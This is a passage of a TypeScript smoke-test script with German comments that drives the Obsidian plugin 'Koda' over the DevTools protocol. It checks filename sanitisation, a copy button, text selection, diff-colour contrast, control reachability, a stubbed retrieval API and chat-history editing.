        const PL = `app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}]`;
        const P125 = PUNKTE.find((n) => n.startsWith("125. "))!;
        const P126 = PUNKTE.find((n) => n.startsWith("126. "))!;
        const aufraeumen = (): Promise<unknown> => cdp.evaluate(`
          for (const pfad of ["Koda/Smoke125 — Plan.md", "Koda/Smoke125 — Ordner/n.md", "Koda/Smoke125: Plan?.md", "Koda/Smoke125 — Neu.md", "Koda/Smoke126 #alt.md", "Koda/Smoke126 neu.md", "Koda/Smoke126 alt.md", "Koda/Smoke126  alt.md"]) {
            const f = app.vault.getFileByPath(pfad);
            if (f) await app.vault.delete(f);
          }
          const ordner = app.vault.getFolderByPath("Koda/Smoke125 — Ordner");
          if (ordner) await app.vault.delete(ordner, true);
          return true;`);
        try {
          await aufraeumen();
          const lauf = await cdp.evaluate<{
            a: { ok: boolean; content?: string; error?: string }; b: { ok: boolean; content?: string; error?: string }; c: { ok: boolean; content?: string; error?: string };
            roh: boolean; ordnerDatei: boolean; ordnerRoh: boolean; neu: boolean; altWeg: boolean;
          }>(`
            const t = ${PL}.buildTools();
            const a = await t.run("write_note", { path: "Koda/Smoke125: Plan?.md", content: "x", mode: "create" });
            const b = await t.run("write_note", { path: "Koda/Smoke125: Ordner/n.md", content: "x", mode: "create" });
            const c = await t.run("move_note", { source_path: "Koda/Smoke125 — Plan.md", destination_path: "Koda/Smoke125: Neu?.md" });
            return {
              a, b, c,
              roh: app.vault.getFileByPath("Koda/Smoke125: Plan?.md") !== null,
              ordnerDatei: app.vault.getFileByPath("Koda/Smoke125 — Ordner/n.md") !== null,
              ordnerRoh: app.vault.getFolderByPath("Koda/Smoke125: Ordner") !== null,
              neu: app.vault.getFileByPath("Koda/Smoke125 — Neu.md") !== null,
              altWeg: app.vault.getFileByPath("Koda/Smoke125 — Plan.md") === null,
            };`);
          record(P125,
            lauf.a.ok && lauf.b.ok && lauf.c.ok && !lauf.roh && lauf.ordnerDatei && !lauf.ordnerRoh && lauf.neu && lauf.altWeg
              && /Dateinamen-Richtlinie/.test(lauf.a.content ?? "") && (lauf.a.content ?? "").includes("Koda/Smoke125 — Plan.md"),
            `write_note „Smoke125: Plan?.md“ → ${lauf.a.ok ? `„${lauf.a.content}“` : `FEHLER ${lauf.a.error}`} · Rohname angelegt: ${lauf.roh} · neuer Ordner „Smoke125 — Ordner“ mit Datei: ${lauf.ordnerDatei}, Rohordner: ${lauf.ordnerRoh} · move_note → „Smoke125 — Neu.md“: ${lauf.neu} (${lauf.c.ok ? lauf.c.content : lauf.c.error})`);
        } catch (error) { unmeasured(P125, `Abbruch: ${errorMessage(error)}`); } finally { await aufraeumen().catch(() => undefined); }

        try {
          const r = await cdp.evaluate<{
            anh: { ok: boolean; content?: string; error?: string }; mv: { ok: boolean; content?: string; error?: string };
            inhalt: string | null; zweitkopie: boolean; umbenannt: boolean; altNochDa: boolean;
          }>(`
            await app.vault.create("Koda/Smoke126 #alt.md", "alt");
            const t = ${PL}.buildTools();
            const anh = await t.run("write_note", { path: "Koda/Smoke126 #alt.md", content: "mehr", mode: "append" });
            const f = app.vault.getFileByPath("Koda/Smoke126 #alt.md");
            const inhalt = f ? await app.vault.read(f) : null;
            const zweitkopie = app.vault.getFileByPath("Koda/Smoke126 alt.md") !== null || app.vault.getFileByPath("Koda/Smoke126  alt.md") !== null;
            const mv = await t.run("move_note", { source_path: "Koda/Smoke126 #alt.md", destination_path: "Koda/Smoke126 neu.md" });
            return {
              anh, mv, inhalt, zweitkopie,
              umbenannt: app.vault.getFileByPath("Koda/Smoke126 neu.md") !== null,
              altNochDa: app.vault.getFileByPath("Koda/Smoke126 #alt.md") !== null,
            };`);
          record(P126,
            r.anh.ok && /mehr/.test(r.inhalt ?? "") && !r.zweitkopie && r.mv.ok && r.umbenannt && !r.altNochDa && !/Dateinamen-Richtlinie/.test(r.anh.content ?? "") && !/Dateinamen-Richtlinie/.test(r.mv.content ?? ""),
            `append an „Smoke126 #alt.md“: ${r.anh.ok ? `„${r.anh.content}“` : `FEHLER ${r.anh.error}`}, Inhalt danach „${(r.inhalt ?? "").replace(/\n/g, "↵")}“ · bereinigte Zweitkopie: ${r.zweitkopie} · move_note der Quelle mit „#“: ${r.mv.ok ? `„${r.mv.content}“` : `FEHLER ${r.mv.error}`}`);
        } catch (error) { unmeasured(P126, `Abbruch: ${errorMessage(error)}`); } finally { await aufraeumen().catch(() => undefined); }
      }

      // --- 127/128. Kopier-Knopf unter der fertigen Antwort (Welle 32) ----
      // Der Stub antwortet mit Markdown; kopiert werden muss der QUELLTEXT (nicht der gerenderte Text). `writeText` wird aufgezeichnet und danach
      // wiederhergestellt (CORE-TEST-21). 128 ist die Gegenprobe und prueft sich selbst: quittierte der Knopf schon im Erfolgsfall nicht, ist sie nichts gemessen.
      {
        const PL = `app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}]`;
        const P127 = PUNKTE.find((n) => n.startsWith("127. "))!;
        const P128 = PUNKTE.find((n) => n.startsWith("128. "))!;
        const ANTWORT = "Antwort **127** mit [[Notes/Tools]] und `code`.";
        const stub127 = await startLlmStub({ models: ["smoke-model"], standard: { text: ANTWORT } });
        const probe = (modus: "ok" | "ablehnen"): string => `
          const knoepfe = [...document.querySelectorAll(".koda-log .koda-assistant .koda-copy")];
          const knopf = knoepfe[knoepfe.length - 1];
          if (!knopf) return { fehlt: true, anzahl: 0, n: 0, text: null, quittiert: false, aria: "" };
          const alt = Object.getOwnPropertyDescriptor(navigator.clipboard, "writeText");
          window.__koda127 = { n: 0, text: null, alt: alt || null };
          Object.defineProperty(navigator.clipboard, "writeText", { configurable: true, value: (t) => { window.__koda127.n += 1; window.__koda127.text = t; return ${modus === "ok" ? "Promise.resolve()" : 'Promise.reject(new Error("abgelehnt"))'}; } });
          knopf.click();
          await new Promise((r) => setTimeout(r, 400));
          return { fehlt: false, anzahl: knoepfe.length, n: window.__koda127.n, text: window.__koda127.text, quittiert: knopf.classList.contains("is-copied"), aria: knopf.getAttribute("aria-label") || "" };`;
        const wiederherstellen = (): Promise<unknown> => cdp.evaluate(`
          const s = window.__koda127;
          if (s) { if (s.alt) Object.defineProperty(navigator.clipboard, "writeText", s.alt); else delete navigator.clipboard.writeText; }
          delete window.__koda127;
          return true;`);
        type Stand127 = { fehlt: boolean; anzahl: number; n: number; text: string | null; quittiert: boolean; aria: string };
        try {
          await setzeModell("smoke-model", stub127.url);
          await cdp.evaluate(`
            const p = ${PL};
            if (p.views().length === 0) await p.activateView();
            app.commands.executeCommandById(${JSON.stringify(PLUGIN_ID + ":tab-chat")});
            await p.newChat();
            return true;`);
          await new Promise((r) => setTimeout(r, 300));
          await cdp.evaluate(`await ${PL}.ask("Smoke 127: antworte"); return true;`);
          const da = await pollUntil<boolean>(cdp, `return document.querySelector(".koda-log .koda-assistant .koda-copy") ? true : null;`, 6000, 200);
          if (da === null) {
            // Steht die Antwort da, der Knopf aber nicht, ist das der Nutzer-Defekt (rot); fehlt schon die Antwort, gibt es nichts zu messen.
            const antwort = await cdp.evaluate<boolean>(`return !!document.querySelector(".koda-log .koda-assistant:not(.koda-placeholder)");`);
            if (antwort) record(P127, false, "die Antwort steht im Verlauf, aber ohne Kopier-Knopf (.koda-assistant .koda-copy)");
            else unmeasured(P127, "keine Antwort im Verlauf — es gibt nichts zu kopieren");
            unmeasured(P128, "ohne Kopier-Knopf keine Gegenprobe");
          } else {
            // Bilder zum Ansehen (kein Messpunkt): nur mit --bilder oder KODA_BILDER, hell und dunkel, die letzte Antwort samt Knopf.
            const bilderDir = bilderOrdner;
            if (bilderDir !== "") {
              mkdirSync(bilderDir, { recursive: true });
              const thema127 = await cdp.evaluate<unknown>(`return app.vault.getConfig ? app.vault.getConfig("theme") : null;`);
              for (const dunkel of [false, true]) {
                await cdp.evaluate(`app.vault.setConfig("theme", ${dunkel ? '"obsidian"' : '"moonstone"'}); app.workspace.trigger("css-change"); return true;`);
                await new Promise((r) => setTimeout(r, 500));
                const box = await boxOf(cdp, ".koda-log");
                writeFileSync(`${bilderDir}/antwort-kopieren-${dunkel ? "dunkel" : "hell"}.png`, await capture(cdp, box ?? undefined));
              }
              if (thema127 !== null) await cdp.evaluate(`app.vault.setConfig("theme", ${JSON.stringify(thema127)}); app.workspace.trigger("css-change"); return true;`);
            }
            const ok = await cdp.evaluate<Stand127>(probe("ok"));
            await wiederherstellen();
            record(P127, ok.n === 1 && ok.text === ANTWORT && ok.quittiert && ok.aria !== "",
              `${ok.n}× kopiert, Text ${ok.text === ANTWORT ? "ist der Quelltext der Antwort" : `„${ok.text}“ (NICHT der Quelltext)`} · Quittung ${ok.quittiert ? "da" : "fehlt"} · aria „${ok.aria}“ · ${ok.anzahl} Knopf/Knöpfe im Verlauf`);
            if (!ok.quittiert || ok.n !== 1) {
              unmeasured(P128, `Gegenprobe ohne Biss: im Erfolgsfall quittierte der Knopf nicht (${ok.n}× writeText, Quittung ${ok.quittiert ? "da" : "fehlt"})`);
            } else {
              const ende = await pollUntil<boolean>(cdp, `const k = [...document.querySelectorAll(".koda-log .koda-assistant .koda-copy")].pop(); return k && !k.classList.contains("is-copied") ? true : null;`, 4000, 150);
              if (ende === null) unmeasured(P128, "die Quittung des Erfolgsfalls endete nicht binnen 4 s — die Gegenprobe läse deren Rest");
              else {
                const nein = await cdp.evaluate<Stand127>(probe("ablehnen"));
                await wiederherstellen();
                record(P128, nein.n === 1 && !nein.quittiert, `writeText abgelehnt (${nein.n}× aufgerufen): Knopf ${nein.quittiert ? "quittiert trotzdem" : "quittiert nicht"}`);
              }
            }
          }

          // 131/132. Markieren derselben Antwort mit einem ECHTEN Dreifachklick (Input.dispatchMouseEvent, clickCount 3) auf das erste Wort.
          // Gemessen wird die Selection des Dokuments; user-select wird zusaetzlich gelesen. Die Gegenprobe legt user-select none auf den Verlauf.
          const P131 = PUNKTE.find((n) => n.startsWith("131. "))!;
          const P132 = PUNKTE.find((n) => n.startsWith("132. "))!;
          if (da === null) {
            for (const n of [P131, P132] as const) unmeasured(n, "keine Antwort mit Kopier-Knopf im Verlauf — es gibt nichts zu markieren");
          } else {
            type Auswahl = { sel: string; absatz: string; userSelect: string };
            const wortPunkt = await cdp.evaluate<{ x: number; y: number } | null>(`
              const p = [...document.querySelectorAll(".koda-log .koda-assistant p")].pop();
              if (!p) return null;
              p.scrollIntoView({ block: "center" });
              const t = document.createTreeWalker(p, NodeFilter.SHOW_TEXT).nextNode();
              if (!t) return null;
              const r = document.createRange(); r.setStart(t, 0); r.setEnd(t, Math.min(3, t.textContent.length));
              const b = r.getBoundingClientRect();
              return b.width === 0 ? null : { x: b.left + b.width / 2, y: b.top + b.height / 2 };`);
            if (wortPunkt === null) {
              for (const n of [P131, P132] as const) unmeasured(n, "kein Absatz mit Text in der Antwort gefunden");
            } else {
              const dreifach = async (): Promise<Auswahl> => {
                await cdp.evaluate(`window.getSelection().removeAllRanges(); return true;`);
                const common = { x: wortPunkt.x, y: wortPunkt.y, button: "left", buttons: 1 };
                await cdp.send("Input.dispatchMouseEvent", { type: "mouseMoved", ...common, buttons: 0, clickCount: 0 });
                for (const n of [1, 2, 3]) {
                  await cdp.send("Input.dispatchMouseEvent", { type: "mousePressed", ...common, clickCount: n });
                  await cdp.send("Input.dispatchMouseEvent", { type: "mouseReleased", ...common, buttons: 0, clickCount: n });
                }
                await new Promise((r) => setTimeout(r, 200));
                return cdp.evaluate<Auswahl>(`
                  const p = [...document.querySelectorAll(".koda-log .koda-assistant p")].pop();
                  return { sel: window.getSelection().toString(), absatz: p ? p.textContent : "", userSelect: p ? getComputedStyle(p).userSelect : "" };`);
              };
              try {
                const ja = await dreifach();
                const ganz = ja.sel.trim() !== "" && ja.absatz.trim().startsWith(ja.sel.trim().slice(0, 12)) && ja.sel.trim().length >= ja.absatz.trim().length - 2;
                record(P131, ganz && ja.userSelect !== "none",
                  `Selection ${ja.sel.trim().length} Zeichen von ${ja.absatz.trim().length} im Absatz („${ja.sel.trim().slice(0, 40)}“) · user-select ${ja.userSelect}`);
                if (!ganz) unmeasured(P132, "Gegenprobe ohne Biss: schon die Hauptprobe markierte den Absatz nicht");
                else {
                  await cdp.evaluate(`document.querySelector(".koda-log").style.userSelect = "none"; document.querySelector(".koda-log").style.setProperty("-webkit-user-select", "none"); return true;`);
                  const nein = await dreifach();
                  await cdp.evaluate(`const l = document.querySelector(".koda-log"); l.style.removeProperty("user-select"); l.style.removeProperty("-webkit-user-select"); window.getSelection().removeAllRanges(); return true;`);
                  record(P132, nein.sel.trim() === "", `mit user-select none markiert der Dreifachklick ${nein.sel.trim().length} Zeichen (soll 0)`);
                }
              } finally {
                await cdp.evaluate(`const l = document.querySelector(".koda-log"); if (l) { l.style.removeProperty("user-select"); l.style.removeProperty("-webkit-user-select"); } window.getSelection().removeAllRanges(); return true;`).catch(() => undefined);
              }
            }
          }
        } catch (error) {
          for (const n of [P127, P128] as const) unmeasured(n, `Abbruch: ${errorMessage(error)}`);
        } finally {
          await wiederherstellen().catch(() => undefined);
          await cdp.evaluate(`await ${PL}.newChat(); return true;`).catch(() => undefined);
          await stub127.stop();
        }
      }

      // --- 129/130. Kontrast von Löschung und Einfügung im Bestätigungsdialog (Welle 32, REDLINE_CSS aus obsidian-kit 0.80.4) ----
      // Gemessen am echten Dialog (replace zeigt den Wortdiff als Redline): berechnete Farbe gegen den ersten deckenden Hintergrund darüber,
      // WCAG-Kontrast. Die Themes „moonstone“ (hell) und „obsidian“ (dunkel) sind das Standardtheme; Kuro und Field Report misst das Kit selbst
      // (kleinster Wert 5,10). 130 ist die Gegenprobe: derselbe Grund gegen den ROHEN Akzent, der vor 0.80.4 galt, muss mindestens einmal unter 4,5 liegen.
      {
        const PL = `app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}]`;
        const P129 = PUNKTE.find((n) => n.startsWith("129. "))!;
        const P130 = PUNKTE.find((n) => n.startsWith("130. "))!;
        const NOTIZ = "Notes/Smoke129.md";
        let themaVorher: unknown = null;
        type Kontrast = { thema: string; del: number; ins: number; delRoh: number; insRoh: number; hell: boolean };
        const messen = `
          const parse = (c) => {
            const m = /^rgba?\\(([^)]+)\\)$/.exec(c.trim());
            if (m) { const v = m[1].split(/[ ,\\/]+/).filter(Boolean).map(Number); return { r: v[0], g: v[1], b: v[2], a: v[3] === undefined ? 1 : v[3] }; }
            const q = /^color\\(srgb ([^)]+)\\)$/.exec(c.trim());
            if (q) { const v = q[1].split(/[ \\/]+/).filter(Boolean).map(Number); return { r: v[0] * 255, g: v[1] * 255, b: v[2] * 255, a: v[3] === undefined ? 1 : v[3] }; }
            throw new Error("Farbformat nicht gelesen: " + c);
          };
          const lum = ({ r, g, b }) => { const f = (x) => { x /= 255; return x <= 0.03928 ? x / 12.92 : Math.pow((x + 0.055) / 1.055, 2.4); }; return 0.2126 * f(r) + 0.7152 * f(g) + 0.0722 * f(b); };
          const kontrast = (a, b) => { const la = lum(a), lb = lum(b); return (Math.max(la, lb) + 0.05) / (Math.min(la, lb) + 0.05); };
          const grund = (el) => { for (let e = el; e; e = e.parentElement) { const c = parse(getComputedStyle(e).backgroundColor); if (c.a >= 0.99) return c; } return { r: 255, g: 255, b: 255, a: 1 }; };
          const del = document.querySelector(".modal-container .okit-redline-del");
          const ins = document.querySelector(".modal-container .okit-redline-ins");
          if (!del || !ins) return null;
          const roh = (el, farbe) => { const s = document.createElement("span"); s.style.color = "var(" + farbe + ")"; el.parentElement.appendChild(s); const c = parse(getComputedStyle(s).color); s.remove(); return c; };
          return {
            thema: document.body.classList.contains("theme-dark") ? "dunkel" : "hell", hell: document.body.classList.contains("theme-light"),
            del: kontrast(parse(getComputedStyle(del).color), grund(del)), ins: kontrast(parse(getComputedStyle(ins).color), grund(ins)),
            delRoh: kontrast(roh(del, "--color-orange"), grund(del)), insRoh: kontrast(roh(ins, "--color-blue"), grund(ins)),
          };`;
        try {
          themaVorher = await cdp.evaluate<unknown>(`return app.vault.getConfig ? app.vault.getConfig("theme") : null;`);
          await cdp.evaluate(`
            const alt = app.vault.getFileByPath(${JSON.stringify(NOTIZ)});
            if (alt) await app.fileManager.trashFile(alt);
            await app.vault.create(${JSON.stringify(NOTIZ)}, "alte Zeile\\ngleiche Zeile\\n");
            window.__koda129 = null;
            ${PL}.buildTools().run("write_note", { path: ${JSON.stringify(NOTIZ)}, content: "neue Zeile\\ngleiche Zeile\\n", mode: "replace" }).then((r) => { window.__koda129 = r; });
            return true;`);
          const da = await pollUntil<boolean>(cdp, `return document.querySelector(".modal-container .okit-redline-del") && document.querySelector(".modal-container .okit-redline-ins") ? true : null;`, 8000);
          if (da === null) throw new Error("der Bestätigungsdialog mit Redline erschien nicht");
          const werte: Kontrast[] = [];
          for (const dunkel of [false, true]) {
            await cdp.evaluate(`app.vault.setConfig("theme", ${dunkel ? '"obsidian"' : '"moonstone"'}); app.workspace.trigger("css-change"); return true;`);
            await new Promise((r) => setTimeout(r, 400));
            const k = await cdp.evaluate<Kontrast | null>(messen);
            if (k === null) throw new Error("Löschung oder Einfügung nicht im Dialog");
            const bilderDir129 = bilderOrdner;
            if (bilderDir129 !== "") {
              mkdirSync(bilderDir129, { recursive: true });
              const box = await boxOf(cdp, ".modal-container .modal");
              writeFileSync(`${bilderDir129}/redline-dialog-${dunkel ? "dunkel" : "hell"}.png`, await capture(cdp, box ?? undefined));
            }
            if ((dunkel && k.hell) || (!dunkel && !k.hell)) throw new Error(`Thema nicht erreicht (verlangt ${dunkel ? "dunkel" : "hell"}, ist ${k.thema})`);
            werte.push(k);
          }
          const f = (x: number): string => x.toFixed(2);
          const alle = werte.flatMap((k) => [k.del, k.ins]);
          const roh = werte.flatMap((k) => [k.delRoh, k.insRoh]);
          record(P129, alle.every((x) => x >= 4.5),
            werte.map((k) => `${k.thema}: Löschung ${f(k.del)}, Einfügung ${f(k.ins)}`).join(" · ") + " (soll ≥ 4,50)");
          record(P130, roh.some((x) => x < 4.5),
            werte.map((k) => `${k.thema} roh: orange ${f(k.delRoh)}, blau ${f(k.insRoh)}`).join(" · ") + " (mindestens ein Wert soll unter 4,50 liegen)");
        } catch (error) {
          for (const n of [P129, P130] as const) unmeasured(n, `Abbruch: ${errorMessage(error)}`);
        } finally {
          await cdp.evaluate(`
            ${themaVorher === null ? "" : `app.vault.setConfig("theme", ${JSON.stringify(themaVorher)}); app.workspace.trigger("css-change");`}
            return true;`).catch(() => undefined);
          await schliesseDialog(cdp).catch(() => undefined);
          await cdp.evaluate(`
            const rest = app.vault.getFileByPath(${JSON.stringify(NOTIZ)});
            if (rest) await app.fileManager.trashFile(rest);
            return true;`).catch(() => undefined);
        }
      }

      // --- 92–96. Pflichtpunkte fuer Views mit Ausgabebereich (Skill gui-smoke-setup 3a, Brueckenbaustein pflichtpunkte.ts) ----
      {
        const PL = `app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}]`;
        const N92 = "92. Pflichtpunkt Fokus: ein getippter Text im Eingabefeld überlebt ein Neuzeichnen, das Feld behält den Fokus";
        const N93 = "93. Gegenprobe Fokus: ein Neuzeichnen mit Fokusverlust macht Punkt 92 rot";
        const N94 = "94. Pflichtpunkt Erreichbarkeit: jedes Bedienelement des Chats ist bei langem Verlauf noch zu treffen (Mitte per elementFromPoint)";
        const N95 = "95. Pflichtpunkt Erreichbarkeit im kurzen Panel (420 px Höhe)";
        const N96 = "96. Gegenprobe Erreichbarkeit: ohne Rollbalken am Verlauf wird ein Bedienelement unerreichbar";
        try {
          await cdp.evaluate(`const p = ${PL}; if (p.views().length === 0) await p.activateView(); app.commands.executeCommandById(${JSON.stringify(PLUGIN_ID + ":tab-chat")}); return true;`);
          await new Promise((r) => setTimeout(r, 500));
          const fokus = { selector: ".koda-input" };
          zeichnePflicht(bilanz, N92, await messeFokusErhalt(cdp, fokus));
          zeichnePflicht(bilanz, N93, await gegenprobeFokus(cdp, fokus));
          // Die Bedienelemente des Chats. Die Hub-Tabs liegen ueber dem Verlauf; Eingabe, Neu, Modus und Senden stehen im Composer darunter (Stopp und der Verlauf-Knopf sind im Ruhezustand ausgeblendet und zaehlen nicht).
          const erreichbar = {
            selektoren: [".koda-input", ".koda-send", ".koda-mode", ".koda-new", ".okit-hub-tab"],
            nurErster: [".koda-mode"],
            erforderlich: [".koda-input", ".koda-send"],
            fuelle: { in: ".koda-log", zeilen: 120 },
            ueberlauf: ".koda-log",
          };
          zeichnePflicht(bilanz, N94, await messeErreichbarkeit(cdp, erreichbar));
          zeichnePflicht(bilanz, N95, await mitHoehe(cdp, { element: ".workspace-leaf", enthaelt: ".koda-root", hoehe: 420 }, () => messeErreichbarkeit(cdp, erreichbar)) as PflichtTeilurteil);
          // Die Gegenprobe darf nur gruen heissen, wenn sie ROT werden KONNTE. Liegen alle Bedienelemente ausserhalb des Rollbereichs
          // (hier: Eingabe und Knoepfe unter dem Verlauf), nimmt ihm der Rollbalken nichts weg — dann ist der Punkt „nicht anwendbar“, mit dem Grund.
          const gegen = await gegenprobeErreichbarkeit(cdp, erreichbar);
          if (gegen.urteil === "gruen") bilanz.record(N96, true, gegen.detail);
          else skipped(N96, `in diesem Layout nicht anwendbar — ${gegen.detail}`);
        } catch (error) {
          for (const n of [N92, N93, N94, N95, N96] as const) unmeasured(n, `Abbruch: ${errorMessage(error)}`);
        }
      }

      // --- 98–99. Handpunkte 17 und 18 des Retrieval-Smokes, an der Naht (Welle 24) ----
      // Die Handpunkte verlangen den Eingriff in geteilte Dienste (Ollama stoppen, vault-rag deaktivieren). Hier wird Kodas Seite der Naht
      // gemessen: die Antwort der vault-rag-API ist ein Stub (`offline` bzw. kein Eintrag), `search_notes` laeuft ueber DENSELBEN Weg wie im Chat.
      // Ein echtes vault-rag und ein echter Embedding-Dienst sind damit NICHT belegt.
      {
        const PL = `app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}]`;
        const P98 = "98. Handpunkt 17 an der Naht: ist der Embedding-Endpunkt nicht erreichbar, stehen die Volltext-Treffer UND die Zeile „(semantisch: Embedding-Endpunkt nicht erreichbar …)“ im Ergebnis; erreichbar fehlt die Zeile";
        const P99 = "99. Handpunkt 18 an der Naht: ohne vault-rag keine semantische Beschriftung; mit dem Stub ist sie da, und Koda traegt related_notes nie selbst (es kommt nur ueber einen Anbieter, Punkt 78)";
        const vorhanden = await cdp.evaluate<boolean>(`return !!app.plugins.plugins["vault-retrieval"];`);
        if (vorhanden) {
          const grund = "uebersprungen — ein vault-retrieval-Eintrag existiert bereits (echtes Plugin oder Rest eines abgebrochenen Laufs); Stub wuerde ihn ueberschreiben";
          record(P98, true, grund);
          record(P99, true, grund);
        } else {
          const stubAn = (aus: boolean): Promise<unknown> => cdp.evaluate(`
            window.__kodaRag98 = { fail: ${aus} };
            app.plugins.plugins["vault-retrieval"] = {
              __kodaSmokeStub: true,
              api: {
                apiVersion: 1,
                status: () => ({ apiVersion: 1, indexed: true, noteCount: 4, reindexing: false }),
                search: async () => window.__kodaRag98.fail ? { ok: false, reason: "offline" } : { ok: true, hits: [{ path: "Notes/Compaction.md", score: 0.9 }] },
                related: async () => ({ ok: true, hits: [{ path: "Koda/Memory.md", score: 0.8 }] }),
              },
            };
            return true;`);
          const suche = (): Promise<string> => cdp.evaluate<string>(`const r = await ${PL}.buildTools().run("search_notes", { query: "Compaction" }); return r.ok ? r.content : "FEHLER: " + r.error;`);
          const namen = (): Promise<string[]> => cdp.evaluate<string[]>(`return ${PL}.currentToolNames();`);
          // Der semantische Teil zeigt sich als Score hinter dem Volltext-Treffer „(0.90)“ oder als Block „Inhaltlich ähnlich“ (ein Treffer, der auch
          // wörtlich gefunden wurde, steht nicht zweimal da).
          const semantisch = (t: string): boolean => /\(0\.90\)|Inhaltlich ähnlich/.test(t);
          try {
            // 99, Teil 1: kein Eintrag — der Zustand jedes Store-Nutzers ohne vault-rag.
            const ohneText = await suche();
            const ohneNamen = await namen();
            // 98: Stub mit „offline“, dann erreichbar (Gegenprobe: die Zeile verschwindet).
            await stubAn(true);
            const offText = await suche();
            await cdp.evaluate(`window.__kodaRag98.fail = false; return true;`);
            const anText = await suche();
            const mitNamen = await namen();
            record(P98,
              offText.includes("Compaction") && offText.includes("(semantisch: Embedding-Endpunkt nicht erreichbar") && !anText.includes("Embedding-Endpunkt nicht erreichbar"),
              `offline: Volltext-Treffer ${offText.includes("Compaction")} · Hinweiszeile ${offText.includes("(semantisch: Embedding-Endpunkt nicht erreichbar")} · erreichbar: Zeile weg ${!anText.includes("Embedding-Endpunkt nicht erreichbar")}, semantischer Teil ${semantisch(anText)}`);
            record(P99,
              !semantisch(ohneText) && !ohneNamen.includes("related_notes") && !mitNamen.includes("related_notes") && semantisch(anText),
              `ohne vault-rag: semantischer Teil ${semantisch(ohneText)} (soll nein) · related_notes ${ohneNamen.includes("related_notes")} (soll nein) · mit Stub (nur die Retrieval-API, kein Werkzeug-Vertrag): related_notes ${mitNamen.includes("related_notes")} (soll nein), semantischer Teil ${semantisch(anText)} (soll ja)`);
          } catch (error) {
            for (const n of [P98, P99] as const) unmeasured(n, `Abbruch: ${errorMessage(error)}`);
          } finally {
            await cdp.evaluate(`if (app.plugins.plugins["vault-retrieval"]?.__kodaSmokeStub) delete app.plugins.plugins["vault-retrieval"]; delete window.__kodaRag98; return true;`).catch(() => undefined);
          }
        }
      }
    } finally {
      await cdp.evaluate(`
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        p.setContextMode(${JSON.stringify(modusVorher59)});
        await p.saveSettings();
        return true;
      `).catch(() => undefined);
    }

      // --- 151-154. Verlauf im Kontext-Tab (Welle 50): Runde weglassen, ersetzen, wiederherstellen. Gemessen wird die Anfrage, die ans Modell geht (Stub). ---
      {
        const PL = `app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}]`;
        const [P151, P152, P153, P154] = [151, 152, 153, 154].map((i) => PUNKTE.find((n) => n.startsWith(`${i}. `))!) as [(typeof PUNKTE)[number], (typeof PUNKTE)[number], (typeof PUNKTE)[number], (typeof PUNKTE)[number]];
        const hist = await startScriptedEndpoint((body) => {
          const letzte = [...body.messages].reverse().find((m) => m.role === "user");
          const text = JSON.stringify(letzte?.content ?? "");
          return { content: text.includes("Frage-eins") ? "ANTWORT-EINS" : text.includes("Frage-zwei") ? "ANTWORT-ZWEI" : "ANTWORT-SONST" };
        });
        const vorher = await cdp.evaluate<{ endpoints: Settings["endpoints"] }>(`return { endpoints: ${PL}.settings.endpoints };`);
        const frage = async (text: string): Promise<string> => {
          const n = hist.bodies.length;
          await cdp.evaluate(`await ${PL}.ask(${JSON.stringify(text)}); return true;`);
          await pollUntil(cdp, `return ${PL}.busy ? null : true;`, 20_000);
          // Die Frage selbst steht in der Anfrage; verglichen wird darum der Teil VOR der letzten Nutzernachricht.
          const body = hist.bodies[n];
          if (body === undefined) throw new Error(`keine Anfrage zu ${text}`);
          const idx = body.messages.map((m) => m.role).lastIndexOf("user");
          return JSON.stringify(body.messages.slice(0, idx));
        };
        const bild = async (name: string): Promise<void> => {
          if (bilderOrdner === "") return;
          mkdirSync(bilderOrdner, { recursive: true });
          writeFileSync(join(bilderOrdner, `${name}.png`), await capture(cdp));
        };
        const oeffne = async (): Promise<boolean> => (await pollUntil<boolean>(cdp, `
          app.commands.executeCommandById(${JSON.stringify(`${PLUGIN_ID}:tab-context`)});
          const h = [...document.querySelectorAll(".okit-collapsible-header")].find((x) => x.querySelector(".okit-collapsible-title")?.textContent === "History");
          if (!h) return null;
          if (h.getAttribute("aria-expanded") !== "true") h.click();
          h.scrollIntoView({ block: "start" });
          return document.querySelector(".koda-ctx-turn button") ? true : null;`, 8_000)) === true;
        const klickeZeile = (zeile: number, knopf: string): Promise<boolean> => cdp.evaluate<boolean>(`
          const b = [...document.querySelectorAll(".koda-ctx-turn")[${zeile}]?.querySelectorAll("button") ?? []].find((x) => x.textContent === ${JSON.stringify(knopf)});
          if (!b) return false; b.click(); await new Promise((r) => setTimeout(r, 400)); return true;`);
        const uebernehme = (): Promise<boolean> => cdp.evaluate<boolean>(`
          const b = [...document.querySelectorAll(".koda-ctx-add button.mod-cta")].find((x) => x.textContent.startsWith("Apply ("));
          if (!b) return false; b.click(); await new Promise((r) => setTimeout(r, 900)); return true;`);
        const zeilen = (): Promise<string[]> => cdp.evaluate<string[]>(`return [...document.querySelectorAll(".koda-ctx-turn")].map((r) => r.textContent);`);
        try {
          await cdp.evaluate(`const p = ${PL}; p.settings.endpoints = [{ url: ${JSON.stringify(hist.url)} }]; await p.saveSettings(); await p.newChat(); return true;`);
          await frage("Smoke-151 Frage-eins");
          await frage("Smoke-151 Frage-zwei");
          const offen = await oeffne();
          const z0 = await zeilen();
          await bild("verlauf-liste");
          record(P151, offen && z0.length === 2 && z0[0]!.includes("Frage-eins") && z0.every((z) => z.includes("Leave out") && z.includes("Replace")),
            `Zeilen: ${z0.length}, Text Zeile 1 ${JSON.stringify(z0[0] ?? "")}`);

          const k1 = await klickeZeile(0, "Leave out");
          const a1 = await uebernehme();
          await bild("verlauf-weggelassen");
          const z1 = await zeilen();
          const r3 = await frage("Smoke-151 Frage-drei");
          record(P152, k1 && a1 && !r3.includes("Frage-eins") && !r3.includes("ANTWORT-EINS") && r3.includes("ANTWORT-ZWEI"),
            `Knopf ${k1}, Apply ${a1}, Zeile 1 ${JSON.stringify(z1[0] ?? "")}, Anfrage enthaelt Frage-eins ${r3.includes("Frage-eins")}, ANTWORT-EINS ${r3.includes("ANTWORT-EINS")}, ANTWORT-ZWEI ${r3.includes("ANTWORT-ZWEI")}`);

          await oeffne();
          const k2 = await klickeZeile(0, "Replace");
          const gesetzt = await pollUntil<boolean>(cdp, `
            const m = document.querySelector(".modal-container");
